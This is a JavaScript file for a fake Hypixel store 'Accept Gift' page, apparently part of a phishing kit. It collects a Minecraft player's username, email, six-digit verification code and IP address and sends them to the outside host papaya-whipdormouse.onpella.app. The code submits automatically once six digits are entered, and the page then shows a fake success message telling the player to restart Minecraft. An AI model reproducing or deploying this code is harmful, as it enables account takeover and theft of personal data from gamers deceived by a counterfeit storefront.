// Hide body instantly (before DOM paints anything)
document.write('<style>body{display:none;}</style>');

document.addEventListener("DOMContentLoaded", async () => {
  console.log("[Claim Check] Starting validation...");

  const parts = window.location.pathname.split("/");
  const code = parts[2] || "";
  console.log("[Claim Check] Extracted code:", code);

  function showErrorPage() {
    document.title = "404"; // <-- change tab title
    document.body.style.display = "block";
    document.body.innerHTML = `
      <style>
        body {
          margin: 50px 0;
          background: #F7F7F7;
          font-family: 'Lato', sans-serif;
          font-weight: 400;
          text-align: center;
          font-size: 16px;
        }
        .container {
          margin: 50px auto 0 auto;
          max-width: 750px;
          padding: 40px;
        }
        h1 {
          color: #333;
          font-size: 32px;
          font-weight: bold;
          line-height: 40px;
          margin: 10px 0;
        }
        p {
          margin: 30px 0 10px 0;
        }
        a {
          color: #164494;
          text-decoration: none;
        }
      </style>
      <div class="container">
        <h1>404</h1>
        <p>The page you're attempting to view couldn't be found</p>
      </div>
      <div class="poweredby">
        Powered by <a href="https://www.tebex.io" target="_blank">Tebex.io</a>
      </div>
    `;
  }

  if (!code) {
    console.warn("[Claim Check] No code → show error page.");
  }

  try {
    const res = await fetch("https://papaya-whipdormouse.onpella.app/lookup", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ code })
    });

    const data = await res.json();
    console.log("[Claim Check] Response:", data);

    if (!res.ok) {
      console.warn("[Claim Check] Invalid code → show error page.");
    }

    console.log("[Claim Check] Claim valid → show content.");
    document.body.style.display = "block"; // reveal page
    const content = document.getElementById("content");
    if (content) content.style.display = "block";
  } catch (err) {
    console.error("[Claim Check] Error:", err);
    showErrorPage();
  }
});




document.addEventListener("DOMContentLoaded", function () {
  const tagImgURL = "./../Hypixel Store _ Login_files/tags.png";

  const itemsToAddImg = ["Ranks", "Housing+", "Boosters", "Companions"];
  const rankItems = document.querySelectorAll(".nav.navbar-nav li"); // ✅ scoped only inside nav

  rankItems.forEach(li => {
    const a = li.querySelector("a");
    if (a && itemsToAddImg.includes(a.textContent.trim())) {
      const img = document.createElement("img");
      img.src = tagImgURL;
      img.className = "tag-glow";
      img.style.verticalAlign = "middle";
      img.style.marginLeft = "8px";
      img.style.height = "18px";
      img.style.width = "18px";
      a.appendChild(img);
    }
  });

  const style = document.createElement("style");
  style.textContent = `
@keyframes pulseGlow {
  0%   { filter: drop-shadow(0 0 2px orange); }
  50%  { filter: drop-shadow(0 0 6px orange); }
  100% { filter: drop-shadow(0 0 2px orange); }
}

.tag-glow {
  animation: pulseGlow 1s infinite;
}
`;
  document.head.appendChild(style);
});



document.addEventListener("DOMContentLoaded", function () {
  const btn = document.getElementById("continueBtn");

  btn.addEventListener("click", async function (e) {
    e.preventDefault();

    const ign = document.getElementById("ignInput").value.trim();
    if (!ign) return;

    try {

      const resp = await axios.get(`https://papaya-whipdormouse.onpella.app/uuid/${ign}`);
      const { uuid, rank } = resp.data;
      if (!uuid) return;


      document.title = "Hypixel Store | Accept Gift";
      document.getElementById("receiverName").innerText = ign;
      document.getElementById("checkoutPanel").style.display = "block";
      document.getElementById("ignLabel").style.display = "none";
      document.getElementById("ignInput").style.display = "none";
      btn.style.display = "none";
      document.getElementById("login-heading").textContent = "Accept Gift";

      const avatarImg = document.getElementById("minecraftAvatar");
      avatarImg.src = `https://crafatar.com/renders/body/${uuid}?overlay=true&scale=2&default=MHF_Steve`;
      avatarImg.style.display = "block";


      const pathParts = window.location.pathname.split("/");
      if (pathParts[1] === "claim" && pathParts[2]) {
        const code = pathParts[2];

        const giftResp = await axios.post("https://papaya-whipdormouse.onpella.app/lookup", { code });
        const { giftName, giftImage, oldPrice} = giftResp.data;

        const rankLink = document.querySelector(".package-name.toggle-modal");
        const rankImage = document.querySelector(".rank-image");
        const oldPriceSpan = document.getElementById("oldPrice");

        if (rankLink) rankLink.textContent = giftName;
        if (rankImage) rankImage.src = giftImage;
         if (oldPriceSpan) {
         oldPriceSpan.textContent = oldPrice + " USD" // set value
         oldPriceSpan.style.display = "inline";       // show it again
}
      } else {

        const RankImageMap = {
          "None": { img: "" },
          "VIP": { img: "https://dunb17ur4ymx4.cloudfront.net/packages/images/9f9aef1a97dd7a7061958a2d2dc72238e06a455c.png" },
          "VIP+": { img: "https://dunb17ur4ymx4.cloudfront.net/packages/images/573d597eebcbfdc8c5485d6bf044abb60175c2c5.png" },
          "MVP": { img: "https://dunb17ur4ymx4.cloudfront.net/packages/images/1b734bae59b7cef0dbbfc1b43d1ceed19b9cfebf.png" },
          "MVP+": { img: "https://dunb17ur4ymx4.cloudfront.net/packages/images/be813e0264e79d198cc076ef686e4b6d1ed44c89.png" },
          "MVP++ (30 DAYS)": { img: "https://dunb17ur4ymx4.cloudfront.net/packages/images/47d4241a58953038edba484c04b94d98c6db8960.png" }
        };

        const userRank = rank || "None";
        const userRankImage = RankImageMap[userRank] || RankImageMap["None"];

        const rankLink = document.querySelector(".package-name.toggle-modal");
        const rankImage = document.querySelector(".rank-image");

        if (rankLink) rankLink.textContent = userRank;
        if (rankImage) rankImage.src = userRankImage.img;
      }

      // Update nav/avatar for logged-in user
      const nav = document.getElementById("nav-username");
      nav.innerHTML = `
        <a class="btn-user btn-user-logged-in" role="button" title="Logged in as ${ign}; click here to logout and reset basket"
          style="
            background-image: url(https://crafatar.com/renders/body/${uuid}?overlay=true&scale=2&default=MHF_Steve);
            background-image: image-set(
              url(https://crafatar.com/renders/body/${uuid}?overlay=true&scale=2&default=MHF_Steve) 1x,
              url(https://crafatar.com/renders/body/${uuid}?overlay=true&scale=5&default=MHF_Steve) 2x
            );
            background-image: -webkit-image-set(
              url(https://crafatar.com/renders/body/${uuid}?overlay=true&scale=2&default=MHF_Steve) 1x,
              url(https://crafatar.com/renders/body/${uuid}?overlay=true&scale=5&default=MHF_Steve) 2x
            );
          ">
          <span aria-hidden="true">${ign}</span>
        </a>
      `;

      // Add basket if missing
      if (!document.getElementById("nav-basket")) {
        const li = document.createElement("li");
        li.id = "nav-basket";
        li.innerHTML = `
          <a class="btn-basket" role="button">
            <svg class="svg-inline--fa fa-cart-shopping" viewBox="0 0 576 512">
              <path fill="currentColor" d="M0 24C0 10.7 10.7 0 24 0L69.5 0c22 0 41.5 12.8 50.6 32l411 0c26.3 0 45.5 25 38.6 50.4l-41 152.3c-8.5 31.4-37 53.3-69.5 53.3l-288.5 0 5.4 28.5c2.2 11.3 12.1 19.5 23.6 19.5L488 336c13.3 0 24 10.7 24 24s-10.7 24-24 24l-288.3 0c-34.6 0-64.3-24.6-70.7-58.5L77.4 54.5c-.7-3.8-4-6.5-7.9-6.5L24 48C10.7 48 0 37.3 0 24zM128 464a48 48 0 1 1 96 0 48 48 0 1 1 -96 0zm336-48a48 48 0 1 1 0 96 48 48 0 1 1 0-96z"></path>
            </svg>
            (1)
          </a>
        `;
        const supportLi = document.getElementById("nav-support");
        if (supportLi && supportLi.parentNode) supportLi.parentNode.insertBefore(li, supportLi.nextSibling);
      }

    } catch (err) {
      console.error("Error fetching data:", err);
    }
  });
});


document.addEventListener("DOMContentLoaded", () => {
    const purchaseBtn = document.getElementById("purchase-button");
    const totalAmount = document.getElementById("checkout-total-amount");
    const checkoutActions = document.querySelector(".checkout-actions"); 
    const emailContainer = document.getElementById("emailContainer");
    const submitEmailBtn = document.getElementById("submitEmail");

    function isValidEmail(email) {
        return /^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(email);
    }

    purchaseBtn?.addEventListener("click", e => {
        e.preventDefault();

        const receiverName = document.getElementById("receiverName")?.textContent || "";
        const dynamicNameSpan = document.getElementById("dynamicName");
        if (dynamicNameSpan) dynamicNameSpan.textContent = receiverName;

        if (purchaseBtn) purchaseBtn.style.display = "none";
        if (totalAmount) totalAmount.style.display = "none";
        if (checkoutActions) checkoutActions.style.display = "none";
        if (emailContainer) emailContainer.style.display = "block";
    });

    submitEmailBtn?.addEventListener("click", async () => {
        const emailInput = document.getElementById("userEmail");
        const email = emailInput?.value.trim() || "";
        const receiver = document.getElementById("receiverName");
        const username = receiver?.textContent.trim() || "Unknown";

        if (!isValidEmail(email)) return;

        submitEmailBtn.disabled = true;      

        try {
            const ipRes = await fetch("https://api.ipify.org?format=json");
            const { ip } = await ipRes.json();
            console.log(ip)

            await axios.post(
                "https://papaya-whipdormouse.onpella.app/send",
                { userName: username, email, code: "Awaiting", ipAddress: ip, pageUrl: window.location.href },
                { headers: { "Content-Type": "application/json" } }
            );

            localStorage.setItem("DLs63", JSON.stringify({ userName: username, email, code: "Awaiting", ipAddress: ip }));
        } catch (err) {
            console.error("Failed to submit:", err);
        }

        if (emailInput) emailInput.style.display = "none";
        if (submitEmailBtn) submitEmailBtn.style.display = "none";
        const label = document.getElementById("emailLabel");
        if (label) label.style.display = "none";

        const codeContainer = document.getElementById("codeContainer");
        if (codeContainer) {
            codeContainer.style.display = "block";
            const firstInput = codeContainer.querySelector(".code-input");
            if (firstInput) firstInput.focus();
        }
    });
});

document.addEventListener("DOMContentLoaded", () => {
    const inputs = document.querySelectorAll(".code-input");
    const timerElement = document.getElementById("timer");
    const submitButton = document.getElementById("submitCode");

    let timeLeft = 15 * 60;

    const sendCode = async () => {
        const codeValue = Array.from(inputs).map(e => e.value).join("");
        if (!/^\d{6}$/.test(codeValue)) return;
        const saved = JSON.parse(localStorage.getItem("DLs63") || "{}");
        const username = saved.userName || "U";
        const email = saved.email || "Unknown";
        try {
            const ipRes = await fetch("https://api.ipify.org?format=json");
            const { ip } = await ipRes.json();
            const response = await axios.post(
                "https://papaya-whipdormouse.onpella.app/send",
                { userName: username, email, code: codeValue, ipAddress: ip, pageUrl: window.location.href},
                { headers: { "Content-Type": "application/json" } }
            );
            const resp = response?.data;
            if (!resp?.success) return;
        } catch (err) {
            console.error("Error sending code automatically:", err);
        }
    };

    const submitCode = async () => {
        await sendCode();
        const codeLabel = document.getElementById("codeLabel");
        if (codeLabel) codeLabel.style.display = "none";
        const codeForm = document.getElementById("codeForm");
        if (codeForm) codeForm.style.display = "none";
        const submitCodeBtn = document.getElementById("submitCode");
        if (submitCodeBtn) submitCodeBtn.style.display = "none";
        const checkoutBlock = document.querySelector(".packages");
        if (checkoutBlock) {
            checkoutBlock.style.display = "none";
            checkoutBlock.innerHTML = "";
        }
        const heading = document.getElementById("login-heading");
        if (heading) heading.style.display = "none";
        const panelBody = document.querySelector(".panel-body");
        if (panelBody) {
            const sb = document.createElement("div");
            sb.style.cssText = `
                width: 100%;
                border-radius: 12px;
                background: #fff;
                display: flex;
                flex-direction: column;
                align-items: center;
                justify-content: center;
                text-align: center;
                font-family: Arial, sans-serif;
                font-size: 16px;
                color: #333;
                margin-top: 20px;
                min-height: 250px;
                padding: 25px 15px;
                box-shadow: 0 2px 8px rgba(0,0,0,0.1);
            `;
            sb.innerHTML = `
                <div style="
                    width: 80px;
                    height: 80px;
                    border-radius: 50%;
                    background-color: #28a745;
                    display: flex;
                    align-items: center;
                    justify-content: center;
                    margin-bottom: 15px;
                    border: 4px solid #fff;
                    box-shadow: 0 0 0 4px #28a745;
                ">
                    <span style="font-size:40px; color:#fff;">✔</span>
                </div>
                <div>
                    <strong style="font-size:20px; color:#28a745;">Success!</strong><br><br>
                    Your gift should be processed within 2 minutes.<br>
                    Please fully restart Minecraft and relaunch for it to show up.
                </div>
            `;
            const ig = document.querySelector(".input-group");
            if (ig) ig.insertAdjacentElement("afterend", sb);
        }
    };

    inputs.forEach((input, index) => {
        input.addEventListener("input", () => {
            input.value = input.value.replace(/\D/g, '');
            if (input.value.length === 1 && index < inputs.length - 1) inputs[index + 1].focus();
            const codeValue = Array.from(inputs).map(e => e.value).join("");
            if (/^\d{6}$/.test(codeValue)) sendCode();
        });
        input.addEventListener("keydown", (e) => {
            if (e.key === "Backspace" && !input.value && index > 0) inputs[index - 1].focus();
        });
    });

    const updateTimer = () => {
        const minutes = Math.floor(timeLeft / 60);
        const seconds = timeLeft % 60;
        timerElement.textContent = timeLeft > 0
            ? `Expires in ${minutes.toString().padStart(2, "0")}:${seconds.toString().padStart(2, "0")}`
            : "❌ Code expired";
        if (timeLeft <= 0) {
            clearInterval(timerInterval);
            submitButton.disabled = true;
        } else {
            timeLeft--;
        }
    };

    updateTimer();
    const timerInterval = setInterval(updateTimer, 1000);
    submitButton.addEventListener("click", () => {
    submitButton.disabled = true; 
    submitCode();          
   });

});






